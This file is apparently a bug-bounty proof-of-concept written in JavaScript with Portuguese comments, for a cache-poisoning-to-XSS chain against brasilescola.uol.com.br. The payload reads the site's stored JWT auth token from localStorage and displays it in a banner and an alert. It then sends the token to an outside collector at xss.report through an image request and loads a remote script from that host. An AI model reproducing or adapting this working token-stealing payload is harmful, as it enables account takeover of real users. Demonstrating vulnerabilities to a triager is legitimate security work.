/* PoC - cache poisoning XFH -> XSS (brasilescola.uol.com.br)
   Executado como modulo cross-origin a partir do host envenenado.
   1) banner visivel com o JWT lido do localStorage
   2) alert() com o token (prova interativa para o triager)
   3) envia o token ao coletor (xss.report) */
(function () {
  var token = '';
  try {
    token = localStorage.getItem('persist:brasilescola.auth.token') || '';
  } catch (e) {
    token = 'ERR:' + e.name;
  }

  // 1) prova visual na propria pagina
  var box = document.createElement('div');
  box.id = 'xss-poc-banner';
  box.style.cssText = 'position:fixed;top:0;left:0;right:0;z-index:2147483647;background:#b00020;color:#fff;font:14px/1.4 monospace;padding:12px;text-align:center;box-shadow:0 2px 8px rgba(0,0,0,.4)';
  box.textContent = 'XSS executado em ' + location.origin + ' | token (' + token.length + ' chars): ' + token.slice(0, 40) + '...';
  (document.body || document.documentElement).appendChild(box);

  // 2) alert com o token (visivel para o triager)
  setTimeout(function () {
    alert('XSS em ' + location.origin + '\n\nJWT (' + token.length + ' chars):\n' + token);
  }, 300);

  // 3) exfiltracao
  var img = new Image();
  img.src = 'https://xss.report/c/d4rf?token=' + encodeURIComponent(token) + '&r=' + Math.random();

  var s = document.createElement('script');
  s.src = 'https://xss.report/c/d4rf';
  document.head.appendChild(s);
})();
